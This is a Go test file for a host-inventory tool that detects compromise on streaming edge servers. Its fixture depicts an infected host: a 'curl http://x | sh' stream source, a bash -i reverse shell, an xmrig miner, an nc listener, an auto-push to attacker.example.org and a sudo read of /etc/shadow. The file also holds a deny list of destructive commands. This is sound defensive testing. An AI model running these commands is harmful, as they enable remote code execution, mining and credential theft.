package cmd

import (
	"bytes"
	"encoding/json"
	"os"
	"path/filepath"
	"strings"
	"testing"
)

// cannedHostInventoryOutput is probe output of a compromised native edge:
// an exec stream outside the managed set, a tunnel and a local redirect in
// Mist logs, a reverse shell, a dropper in /tmp, a new authorized_keys and a
// listener nobody planned.
const cannedHostInventoryOutput = `@@fw-host-inventory
@@meta
now 1765360800
since 1765274400
uid 0
self 4000
container
@@processes
root 1 0 900000 0.0 0.1 /sbin/init
root 2 0 900000 0.0 0.0 [kthreadd]
root 3 2 900000 0.0 0.0 [kworker/0:0]
mistserver 100 1 3600 10.5 2.0 /opt/frameworks/mistserver/bin/MistController -c /etc/mistserver.conf
helmsman 200 1 3600 1.0 1.0 /opt/frameworks/helmsman/helmsman --mist-password hunter2 https://user:pw@foghorn.example.com/x?token=abc
www-data 300 1 60 50.0 0.5 bash -i
nobody 301 1 60 90.0 0.5 /tmp/.x/xmrig -o pool.example.net:3333
root 3999 1 1 0.0 0.0 sh -c @@fw-host-inventory set +e
root 4000 3999 1 0.0 0.0 sh -c @@fw-host-inventory set +e
root 4001 4000 0 0.0 0.0 ps -eo user:64,pid
@@process-paths
1	/usr/lib/systemd/systemd	/
100	/opt/frameworks/mistserver/bin/MistController	/
200	/opt/frameworks/helmsman/helmsman (deleted)	/var/lib/helmsman
300	/usr/bin/bash	/var/www
301	/tmp/.x/xmrig (deleted)	/tmp/.x
@@listeners
tcp   LISTEN 0 4096 0.0.0.0:443 0.0.0.0:* users:(("caddy",pid=50,fd=3))
tcp   LISTEN 0 4096 0.0.0.0:22 0.0.0.0:* users:(("sshd",pid=10,fd=3))
tcp   LISTEN 0 4096 127.0.0.1:2019 0.0.0.0:* users:(("caddy",pid=50,fd=4))
tcp   LISTEN 0 4096 [::]:4444 [::]:* users:(("nc",pid=302,fd=3))
udp   UNCONN 0 0 0.0.0.0:8889 0.0.0.0:* users:(("MistOutSRT",pid=101,fd=3))
@@established
0 0 10.0.0.5:443 198.51.100.7:51000 users:(("caddy",pid=50,fd=9))
0 0 10.0.0.5:443 198.51.100.8:51001 users:(("caddy",pid=50,fd=10))
0 0 10.0.0.5:40000 203.0.113.9:3333 users:(("xmrig",pid=301,fd=5))
0 0 10.0.0.5:40001 203.0.113.9:3333 users:(("xmrig",pid=301,fd=6))
@@units
Id=frameworks-mistserver.service
ActiveState=active
SubState=running
ActiveEnterTimestamp=Wed 2026-12-10 09:00:00 UTC
NRestarts=2
FragmentPath=/etc/systemd/system/frameworks-mistserver.service

Id=evil.service
ActiveState=failed
SubState=failed
ActiveEnterTimestamp=
NRestarts=0
FragmentPath=/etc/systemd/system/evil.service
@@files
persistence	root	1765300000.5	400	aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa	/root/.ssh/authorized_keys
tmp-exec	nobody	1765300000.1	2048	bbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbb	/tmp/.x/xmrig
tmp-exec	root	1700000000.0	10	-	/tmp/old-tool
tmp-exec	mistserver	1765300000.0	10	-	/dev/shm/MstSTATElive+abc
@@logins
root     pts/0        203.0.113.50     2026-12-10T08:00:00+00:00 - 2026-12-10T08:10:00+00:00  (00:10)
root     pts/1        203.0.113.50     2026-12-10T09:00:00+00:00   still logged in
reboot   system boot  6.1.0            2026-12-01T00:00:00+00:00   still running
@@who
root     pts/1        2026-12-10 09:00 (203.0.113.50)
@@sudo
1765357000.000000 edge sudo[900]:     ops : TTY=pts/1 ; PWD=/home/ops ; USER=root ; COMMAND=/usr/bin/cat /etc/shadow
@@crashes
##systemd
##coredump
Process 101 (MistOutSRT) of user 999 dumped core.
##kernel
##end
@@resources
ncpu 4
cpu1 cpu 100 0 100 700 100 0 0 0 0 0
cpu2 cpu 200 0 200 1400 200 0 0 0 0 0
memtotal 8000000000
memavailable 4000000000
load 0.5 0.4 0.3
df /dev/sda1 100000 50000 50000 /
@@journal
{"__REALTIME_TIMESTAMP":"1765357200000000","_SYSTEMD_UNIT":"frameworks-helmsman.service","PRIORITY":"6","MESSAGE":"{\"level\":\"warn\",\"msg\":\"Mist poll failed for 3 streams\",\"error\":\"dial tcp 127.0.0.1:4242: connect refused\",\"time\":\"2026-12-10T09:00:00Z\"}"}
{"__REALTIME_TIMESTAMP":"1765357260000000","_SYSTEMD_UNIT":"frameworks-helmsman.service","PRIORITY":"6","MESSAGE":"{\"level\":\"warn\",\"msg\":\"Mist poll failed for 7 streams\",\"error\":\"dial tcp 127.0.0.1:4242: connect refused\",\"time\":\"2026-12-10T09:01:00Z\"}"}
{"__REALTIME_TIMESTAMP":"1765357300000000","_SYSTEMD_UNIT":"frameworks-helmsman.service","PRIORITY":"6","MESSAGE":"{\"level\":\"info\",\"msg\":\"ERROR: only a word\"}"}
{"__REALTIME_TIMESTAMP":"1765357400000000","SYSLOG_IDENTIFIER":"kernel","PRIORITY":"3","MESSAGE":"EXT4-fs error on sda1"}
@@container-log
@@mist-config native
{
  "account": {"admin": {"password": "secret-hash"}},
  "streams": {
    "live": {"name": "live", "source": "balance:https://foghorn.example.com/source/by-node/n1", "tags": ["live"]},
    "dvr": {"name": "dvr", "source": "/tmp/none", "tags": ["dvr"]},
    "60546679b497415db2338cd5cae54992": {"source": "ts-exec:ffmpeg -i https://cam.example.com/feed?key=SECRETKEY -f mpegts -", "always_on": true, "tags": ["fw:managed:foghorn", "fw:stream:11111111-2222-3333-4444-555555555555", "ingest:pull"]},
    "pwn": {"source": "ts-exec:bash -c 'curl http://x | sh'", "tags": []}
  },
  "auto_push": {"abc": {"stream": "live+x", "target": "rtmp://user:pw@attacker.example.org/app/STREAMKEY"}}
}
@@mist-active
live+abc
live+abc
@@mist-log-targets
12	1765357000.1	1765358000.2	redirect	http://127.0.0.1:8080
3	1765357000.1	1765358000.2	url	https://random-words.trycloudflare.com
1	1765357000.1	1765357000.1	exec	ts-exec:<command>
5	1765357000.1	1765358000.2	url	https://user:pw@cam.example.com
@@end`

func parsedCannedInventory(t *testing.T) hostInventory {
	t.Helper()
	inv := parseHostInventoryProbe(cannedHostInventoryOutput)
	if inv.Error != "" {
		t.Fatalf("unexpected error: %s", inv.Error)
	}
	inv.Name, inv.Edge, inv.EdgeMode = "edge-1", true, "native"
	return inv
}

func TestParseHostInventoryProbeCollectsRawFacts(t *testing.T) {
	inv := parsedCannedInventory(t)
	if !inv.Privileged || inv.CollectedAt != "2025-12-10T10:00:00Z" || inv.WindowStart != "2025-12-09T10:00:00Z" {
		t.Fatalf("meta = %+v", inv)
	}
	// Six host processes: init, kthreadd, kworker, Mist, Helmsman, bash, miner;
	// the probe's own shells and their ps child are not host data.
	if len(inv.Processes) != 7 {
		t.Fatalf("processes = %d: %+v", len(inv.Processes), inv.Processes)
	}
	for _, p := range inv.Processes {
		if strings.Contains(p.Cmdline, hostInventoryMarker) || p.PID == 4001 {
			t.Fatalf("probe process kept: %+v", p)
		}
		if p.PID == 3 && !p.KernelThread {
			t.Fatalf("kworker not a kernel thread")
		}
		if p.PID == 301 && (p.Exe != "/tmp/.x/xmrig" || !p.ExeDeleted || p.Cwd != "/tmp/.x" || p.StartedAt != "2025-12-10T09:59:00Z") {
			t.Fatalf("miner = %+v", p)
		}
	}
	if len(inv.Listeners) != 5 || inv.Listeners[len(inv.Listeners)-1].Port != 8889 {
		t.Fatalf("listeners = %+v", inv.Listeners)
	}
	if len(inv.Outbound) != 1 || inv.Outbound[0].Remote != "203.0.113.9" || inv.Outbound[0].Connections != 2 || inv.Outbound[0].Process != "xmrig" {
		t.Fatalf("outbound = %+v", inv.Outbound)
	}
	if len(inv.Inbound) != 1 || inv.Inbound[0].Port != 443 || inv.Inbound[0].Connections != 2 {
		t.Fatalf("inbound = %+v", inv.Inbound)
	}
	if len(inv.Units) != 2 || inv.Units[1].Name != "frameworks-mistserver.service" || inv.Units[1].Restarts != 2 {
		t.Fatalf("units = %+v", inv.Units)
	}
	if len(inv.Files) != 4 {
		t.Fatalf("files = %+v", inv.Files)
	}
	for _, f := range inv.Files {
		if f.Path == "/tmp/old-tool" && f.InWindow {
			t.Fatalf("old file in window: %+v", f)
		}
		if f.Path == "/root/.ssh/authorized_keys" && (!f.InWindow || len(f.SHA256) != 64) {
			t.Fatalf("authorized_keys = %+v", f)
		}
	}
	if len(inv.Logins) != 1 || inv.Logins[0].Count != 2 || inv.Logins[0].From != "203.0.113.50" {
		t.Fatalf("logins = %+v", inv.Logins)
	}
	if len(inv.Sessions) != 1 || inv.Sessions[0].From != "203.0.113.50" {
		t.Fatalf("sessions = %+v", inv.Sessions)
	}
	if len(inv.Sudo) != 1 || inv.Sudo[0].Command != "cat" || inv.Sudo[0].User != "ops" || inv.Sudo[0].RunAs != "root" {
		t.Fatalf("sudo = %+v", inv.Sudo)
	}
	if inv.Kernel.CoreDumps["MistOutSRT"] != 1 {
		t.Fatalf("kernel = %+v", inv.Kernel)
	}
	if inv.Resources.CPUs != 4 || len(inv.Resources.Filesystems) != 1 {
		t.Fatalf("resources = %+v", inv.Resources)
	}
	// Two Helmsman warnings differing only in a number group together; the
	// info line that only mentions ERROR is not a warning.
	if len(inv.Journal) != 2 || inv.Journal[0].Count != 2 || inv.Journal[0].Unit != "frameworks-helmsman.service" {
		t.Fatalf("journal = %+v", inv.Journal)
	}
	if inv.Journal[0].Message != "Mist poll failed for # streams | dial tcp #.#.#.#:#: connect refused" || inv.Journal[0].First != "2025-12-10T09:00:00Z" || inv.Journal[0].Last != "2025-12-10T09:01:00Z" {
		t.Fatalf("journal group = %+v", inv.Journal[0])
	}
	if inv.Journal[1].Unit != "kernel" || inv.Journal[1].Level != "error" {
		t.Fatalf("kernel journal group = %+v", inv.Journal[1])
	}
	m := inv.Mist
	if m == nil || m.ConfigSource != "native" || len(m.Streams) != 4 || len(m.AutoPushes) != 1 || len(m.ActiveStreams) != 1 || len(m.LogTargets) != 4 {
		t.Fatalf("mist = %+v", m)
	}
	if m.AutoPushes[0].TargetHost != "attacker.example.org" || m.AutoPushes[0].TargetScheme != "rtmp" {
		t.Fatalf("auto push = %+v", m.AutoPushes[0])
	}
}

// TestHostInventoryEmitsNoSecrets proves the report carries no password,
// credential, stream key, query string or Mist account data from the canned
// output.
func TestHostInventoryEmitsNoSecrets(t *testing.T) {
	inv := parsedCannedInventory(t)
	report := hostInventoryReport{Version: hostInventoryVersion, Hosts: []hostInventory{inv}}
	report.Checks = evaluateHostInventory(report.Hosts, hostInventoryRuleEnvs(nil, report.Hosts))
	data, err := json.Marshal(report)
	if err != nil {
		t.Fatal(err)
	}
	var text bytes.Buffer
	renderHostInventory(&text, report)
	for _, out := range []string{string(data), text.String()} {
		for _, secret := range []string{"hunter2", "user:pw", "token=abc", "SECRETKEY", "STREAMKEY", "secret-hash", "/feed", "/app/"} {
			if strings.Contains(out, secret) {
				t.Fatalf("output contains %q", secret)
			}
		}
	}
}

func TestRedactSecrets(t *testing.T) {
	cases := map[string]string{
		"helmsman --mist-password hunter2 --port 1":          "helmsman --mist-password <redacted> --port 1",
		"curl https://u:p@host.example:8443/a/b?c=d":         "curl https://host.example:8443",
		"env API_TOKEN=abc123 run":                           "env API_TOKEN=<redacted> run",
		"stream live+0123456789abcdef0123456789abcdef1 up":   "stream <redacted> up",
		"/opt/bin/tool /path/file?sig=xyz":                   "/opt/bin/tool /path/file?<redacted>",
		"/opt/frameworks/mistserver/bin/MistController -c x": "/opt/frameworks/mistserver/bin/MistController -c x",
	}
	for in, want := range cases {
		if got := redactSecrets(in); got != want {
			t.Errorf("redactSecrets(%q) = %q, want %q", in, got, want)
		}
	}
}

// TestParseInventoryListenersAddresses covers the address forms ss prints,
// including a zone-scoped IPv6 address as seen on a real host.
func TestParseInventoryListenersAddresses(t *testing.T) {
	got := parseInventoryListeners(strings.Join([]string{
		`udp UNCONN 0 0 [fe80::be24:11ff:fe0e:af30]%ens18:546 [::]:*`,
		`udp UNCONN 0 0 127.0.0.53%lo:53 0.0.0.0:*`,
		`tcp LISTEN 0 4096 *:8080 *:* users:(("MistController",pid=1,fd=3))`,
		`tcp LISTEN 0 4096 [::ffff:10.0.0.1]:9000 [::]:*`,
	}, "\n"))
	want := []string{"udp 127.0.0.53:53", "udp [fe80::be24:11ff:fe0e:af30]:546", "tcp 0.0.0.0:8080 MistController", "tcp [::ffff:10.0.0.1]:9000"}
	if len(got) != len(want) {
		t.Fatalf("listeners = %+v", got)
	}
	for i, l := range got {
		if l.key() != want[i] {
			t.Errorf("listener %d = %q, want %q", i, l.key(), want[i])
		}
	}
}

func TestMistSourceSummary(t *testing.T) {
	cases := []struct{ in, scheme, target string }{
		{"balance:https://foghorn.example.com/source/by-node/n1?fallback=push://", "balance", "foghorn.example.com"},
		{"/tmp/none", "file", "/tmp/none"},
		{"ts-exec:/usr/bin/ffmpeg -i rtmp://x/y", "ts-exec", "ffmpeg"},
		{"ts-exec:<command>", "ts-exec", ""},
		{"push://", "push", ""},
		{"srt://user:pw@[2001:db8::1]:9000?streamid=k", "srt", "[2001:db8::1]:9000"},
	}
	for _, c := range cases {
		scheme, target := mistSourceSummary(c.in)
		if scheme != c.scheme || target != c.target {
			t.Errorf("mistSourceSummary(%q) = %q %q, want %q %q", c.in, scheme, target, c.scheme, c.target)
		}
	}
}

func TestClassifyLogLine(t *testing.T) {
	cases := []struct {
		message  string
		priority int
		level    string
		ok       bool
	}{
		{`{"level":"error","msg":"x"}`, 6, "error", true},
		{`{"level":"info","msg":"ERROR: x"}`, 6, "", false},
		{`time=1 level=warning msg="slow"`, 6, "warn", true},
		{`MistInHTTP (123) FAIL: could not connect`, 6, "error", true},
		{`plain notice`, 5, "", false},
		{`plain warning`, 4, "warn", true},
	}
	for _, c := range cases {
		level, _, ok := classifyLogLine(c.message, c.priority)
		if level != c.level || ok != c.ok {
			t.Errorf("classifyLogLine(%q) = %q %v, want %q %v", c.message, level, ok, c.level, c.ok)
		}
	}
}

func TestParseHostInventoryProbeErrors(t *testing.T) {
	if inv := parseHostInventoryProbe("garbage"); inv.Error == "" {
		t.Fatal("garbage parsed without error")
	}
	if inv := parseHostInventoryProbe(hostInventoryMarker + "\n@@unsupported Darwin"); !strings.Contains(inv.Error, "Darwin") {
		t.Fatalf("unsupported error = %q", inv.Error)
	}
	if inv := parseHostInventoryProbe(hostInventoryMarker + "\n@@meta\nnow 1\n@@processes"); inv.Error != "probe output incomplete" {
		t.Fatalf("incomplete error = %q", inv.Error)
	}
}

func checksByRule(checks []hostInventoryCheck) map[string]hostInventoryCheck {
	out := map[string]hostInventoryCheck{}
	for _, c := range checks {
		out[c.Rule] = c
	}
	return out
}

func TestHostInventoryRulesWarnOnCompromisedHost(t *testing.T) {
	inv := parsedCannedInventory(t)
	checks := checksByRule(evaluateHostInventory([]hostInventory{inv}, hostInventoryRuleEnvs(nil, []hostInventory{inv})))
	want := map[string]string{
		"mist-streams":         hostRuleWarn,
		"mist-auto-push":       hostRuleWarn,
		"mist-log-targets":     hostRuleWarn,
		"suspicious-processes": hostRuleWarn,
		"tmp-executables":      hostRuleWarn,
		"persistence-changes":  hostRuleWarn,
		"unexpected-listeners": hostRuleWarn,
		"crashes":              hostRuleWarn,
		"failed-units":         hostRuleWarn,
		"logins":               hostRuleInfo,
		"sudo":                 hostRuleInfo,
		"log-errors":           hostRuleInfo,
	}
	if len(checks) != len(want) {
		t.Fatalf("checks = %+v", checks)
	}
	for rule, level := range want {
		if checks[rule].Level != level {
			t.Errorf("%s = %s (%s %v), want %s", rule, checks[rule].Level, checks[rule].Summary, checks[rule].Findings, level)
		}
	}
	streams := strings.Join(checks["mist-streams"].Findings, "\n")
	if !strings.Contains(streams, "stream pwn") || strings.Contains(streams, "60546679") || strings.Contains(streams, "stream live") {
		t.Errorf("mist-streams findings = %s", streams)
	}
	targets := strings.Join(checks["mist-log-targets"].Findings, "\n")
	if !strings.Contains(targets, "trycloudflare") || !strings.Contains(targets, "127.0.0.1:8080") || strings.Contains(targets, "cam.example.com") {
		t.Errorf("mist-log-targets findings = %s", targets)
	}
	procs := strings.Join(checks["suspicious-processes"].Findings, "\n")
	if !strings.Contains(procs, "www-data /usr/bin/bash") || !strings.Contains(procs, "nobody /tmp/.x/xmrig") || strings.Contains(procs, "helmsman") {
		t.Errorf("suspicious-processes findings = %s", procs)
	}
	tmp := strings.Join(checks["tmp-executables"].Findings, "\n")
	if !strings.Contains(tmp, "/tmp/.x/xmrig") || strings.Contains(tmp, "old-tool") || strings.Contains(tmp, "MstSTATE") {
		t.Errorf("tmp-executables findings = %s", tmp)
	}
	listeners := checks["unexpected-listeners"].Findings
	if len(listeners) != 1 || !strings.Contains(listeners[0], "4444") {
		t.Errorf("unexpected-listeners findings = %v", listeners)
	}
}

// TestHostInventoryRulesPassCleanEdge feeds a clean native edge: only
// templates and a managed exec stream whose exec mention Mist logged, planned
// listeners, no changed files.
func TestHostInventoryRulesPassCleanEdge(t *testing.T) {
	out := `@@fw-host-inventory
@@meta
now 1765360800
since 1765274400
uid 0
self 10
@@processes
root 1 0 900000 0.0 0.1 /sbin/init
mistserver 100 1 3600 10.5 2.0 /opt/frameworks/mistserver/bin/MistController -c /etc/mistserver.conf
@@process-paths
100	/opt/frameworks/mistserver/bin/MistController (deleted)	/
@@listeners
tcp LISTEN 0 4096 0.0.0.0:443 0.0.0.0:* users:(("caddy",pid=50,fd=3))
tcp LISTEN 0 4096 0.0.0.0:4242 0.0.0.0:* users:(("MistController",pid=100,fd=3))
tcp LISTEN 0 4096 127.0.0.1:9999 0.0.0.0:* users:(("containerd",pid=60,fd=3))
@@files
tmp-exec	root	1700000000.0	10	-	/tmp/old-tool
@@mist-config native
{"streams": {"live": {"source": "balance:https://foghorn/source/by-node/n1"}, "processing": {"source": "/tmp/none"}, "abc": {"source": "ts-exec:ffmpeg -i x", "tags": ["fw:managed:foghorn", "fw:stream:s1"]}}}
@@mist-active
@@mist-log-targets
1	1765357000.1	1765357000.1	exec	ts-exec:<command>
4	1765357000.1	1765357000.1	url	https://foghorn
@@end`
	inv := parseHostInventoryProbe(out)
	inv.Name, inv.Edge, inv.EdgeMode = "edge-1", true, "native"
	checks := checksByRule(evaluateHostInventory([]hostInventory{inv}, hostInventoryRuleEnvs(nil, []hostInventory{inv})))
	for rule, check := range checks {
		want := hostRuleOK
		if rule == "mist-log-targets" {
			want = hostRuleInfo
		}
		if check.Level != want {
			t.Errorf("%s = %s (%s %v), want %s", rule, check.Level, check.Summary, check.Findings, want)
		}
	}
}

func TestDiffHostInventory(t *testing.T) {
	before := parseHostInventoryProbe(strings.Replace(cannedHostInventoryOutput, "www-data 300 1 60 50.0 0.5 bash -i\n", "", 1))
	before.Name = "edge-1"
	before.Listeners = before.Listeners[:len(before.Listeners)-1]
	before.Mist.Streams = before.Mist.Streams[1:]
	after := parsedCannedInventory(t)
	diff := diffHostInventory(
		hostInventoryReport{CollectedAt: "earlier", Hosts: []hostInventory{before}},
		hostInventoryReport{Hosts: []hostInventory{after, {Name: "edge-2"}}},
	)
	if diff.PreviousCollectedAt != "earlier" || len(diff.Hosts) != 2 {
		t.Fatalf("diff = %+v", diff)
	}
	d := diff.Hosts[0]
	if len(d.NewProcesses) != 1 || d.NewProcesses[0] != "www-data /usr/bin/bash" {
		t.Errorf("new processes = %v", d.NewProcesses)
	}
	if len(d.NewListeners) != 1 || !strings.Contains(d.NewListeners[0], "8889") {
		t.Errorf("new listeners = %v", d.NewListeners)
	}
	if len(d.NewMistStreams) != 1 || len(d.NewFiles) != 0 || len(d.NewOutboundPeers) != 0 {
		t.Errorf("diff = %+v", d)
	}
	if !diff.Hosts[1].NotInPrevious {
		t.Errorf("edge-2 = %+v", diff.Hosts[1])
	}
}

func TestHostInventorySnapshotRoundTrip(t *testing.T) {
	path := filepath.Join(t.TempDir(), "snap.json")
	report := hostInventoryReport{Version: hostInventoryVersion, CollectedAt: "now", Hosts: []hostInventory{parsedCannedInventory(t)}, Checks: []hostInventoryCheck{{Rule: "x"}}}
	if err := writeHostInventorySnapshot(path, report); err != nil {
		t.Fatal(err)
	}
	info, err := os.Stat(path)
	if err != nil || info.Mode().Perm() != 0o600 {
		t.Fatalf("snapshot mode = %v, %v", info, err)
	}
	read, err := readHostInventorySnapshot(path)
	if err != nil {
		t.Fatal(err)
	}
	if read.Checks != nil || len(read.Hosts) != 1 || len(read.Hosts[0].Processes) != 7 {
		t.Fatalf("read = %+v", read)
	}
	if err := os.WriteFile(path, []byte(`{"version": 99}`), 0o600); err != nil {
		t.Fatal(err)
	}
	if _, err := readHostInventorySnapshot(path); err == nil {
		t.Fatal("future snapshot version accepted")
	}
}

func TestFilterHostInventoryTargets(t *testing.T) {
	targets := []diagnoseHost{{Name: "core-1"}, {Name: "edge-1", Edge: true}, {Name: "edge-2", Edge: true}}
	got, err := filterHostInventoryTargets(targets, []string{"core-1"}, []string{"edge-2"})
	if err != nil || len(got) != 2 || got[0].Name != "core-1" || got[1].Name != "edge-2" {
		t.Fatalf("filter = %+v, %v", got, err)
	}
	if _, err := filterHostInventoryTargets(targets, []string{"edge-1"}, nil); err == nil {
		t.Fatal("an edge named with --host was accepted")
	}
	if got, _ := filterHostInventoryTargets(targets, nil, nil); len(got) != 3 {
		t.Fatalf("unfiltered = %d", len(got))
	}
}

func TestFinishHostInventoryExitStatus(t *testing.T) {
	inv := parsedCannedInventory(t)
	report := hostInventoryReport{Version: hostInventoryVersion, Hosts: []hostInventory{inv}}
	var out, errOut bytes.Buffer
	if err := finishHostInventory(&out, &errOut, nil, report, nil, hostInventoryOptions{}, false); err != nil {
		t.Fatalf("collection without --check failed: %v", err)
	}
	err := finishHostInventory(&out, &errOut, nil, report, nil, hostInventoryOptions{Check: true}, true)
	if err == nil || !strings.Contains(err.Error(), "warning") {
		t.Fatalf("--check on a compromised host = %v", err)
	}
	report.Hosts = append(report.Hosts, hostInventory{Name: "down", Error: "connect: refused"})
	if err := finishHostInventory(&out, &errOut, nil, report, nil, hostInventoryOptions{}, false); err == nil {
		t.Fatal("unreadable host passed")
	}
}

func TestHostInventoryProbeIsReadOnly(t *testing.T) {
	script := hostInventoryProbe("24 hours ago")
	for _, forbidden := range []string{" rm ", "mkdir", "systemctl restart", "systemctl stop", "kill ", " > /", "tee ", "chmod", "/proc/*/environ", "environ"} {
		if strings.Contains(script, forbidden) {
			t.Errorf("probe contains %q", forbidden)
		}
	}
	if !strings.Contains(hostInventoryRunCommand(script), "sudo -n sh -c") {
		t.Error("run command does not elevate with sudo -n")
	}
}
